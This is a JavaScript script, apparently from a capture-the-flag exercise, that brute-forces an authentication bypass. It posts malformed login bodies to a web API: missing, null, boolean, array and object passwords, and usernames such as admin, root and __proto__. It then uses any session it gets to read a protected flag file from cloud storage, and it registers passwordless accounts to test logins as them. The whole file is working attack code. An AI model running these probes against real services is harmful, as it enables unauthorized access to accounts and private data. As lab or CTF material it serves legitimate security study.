import { req } from './cli.mjs';

const B = 'blog-assets-1250000000';
const P = `/cos/${B}/flag-part2.txt`;
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, t.replace(/\s+/g, ' ').slice(0, 60)])[1];
const J = { 'Content-Type': 'application/json' };
const sidOf = r => (r.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
const post = (p, body) => req(p, { method: 'POST', headers: J, body });

const bodies = [
  ['no password key', '{"username":"admin"}'],
  ['password null', '{"username":"admin","password":null}'],
  ['password empty str', '{"username":"admin","password":""}'],
  ['password omitted + extra', '{"username":"admin","remember":true}'],
  ['username only administrator', '{"username":"administrator"}'],
  ['username only root', '{"username":"root"}'],
  ['username only __proto__', '{"username":"__proto__"}'],
  ['username only constructor', '{"username":"constructor"}'],
  ['username only 站主', '{"username":"站主"}'],
  ['username+password undefined-ish 0', '{"username":"admin","password":0}'],
  ['username+password false', '{"username":"admin","password":false}'],
  ['username+password true', '{"username":"admin","password":true}'],
  ['username+password []', '{"username":"admin","password":[]}'],
  ['username+password {}', '{"username":"admin","password":{}}'],
  ['username+password ["x"]', '{"username":"admin","password":["x"]}'],
];

for (const [label, b] of bodies) {
  const r = await post('/api/login', b);
  const sid = sidOf(r);
  let extra = '';
  if (sid) {
    const m = await req('/api/me', { sid });
    const c = await req(P, { sid });
    extra = `\n      me=${m.status} ${m.text} | cos=${c.status}`;
    if (c.status === 200) extra += '\n      !!! COS BODY: ' + c.text;
  }
  console.log(String(r.status).padEnd(4), label.padEnd(32), r.text.slice(0, 60), sid ? 'sid=' + sid.slice(0, 8) + '…' : '', extra);
}

console.log('\n=== register with no password ===');
for (const b of ['{"username":"npwtest1"}', '{"username":"npwtest2","password":null}', '{"username":"npwtest3","password":""}']) {
  const r = await post('/api/register', b);
  console.log(String(r.status).padEnd(4), b.padEnd(40), r.text.slice(0, 50));
}

console.log('\n=== if npwtest1 exists, login with no password ===');
const r2 = await post('/api/login', '{"username":"npwtest1"}');
const s2 = sidOf(r2);
console.log(' ', r2.status, r2.text.slice(0, 60), s2 ? 'sid ok' : 'no sid');
if (s2) console.log('  me:', (await req('/api/me', { sid: s2 })).text);
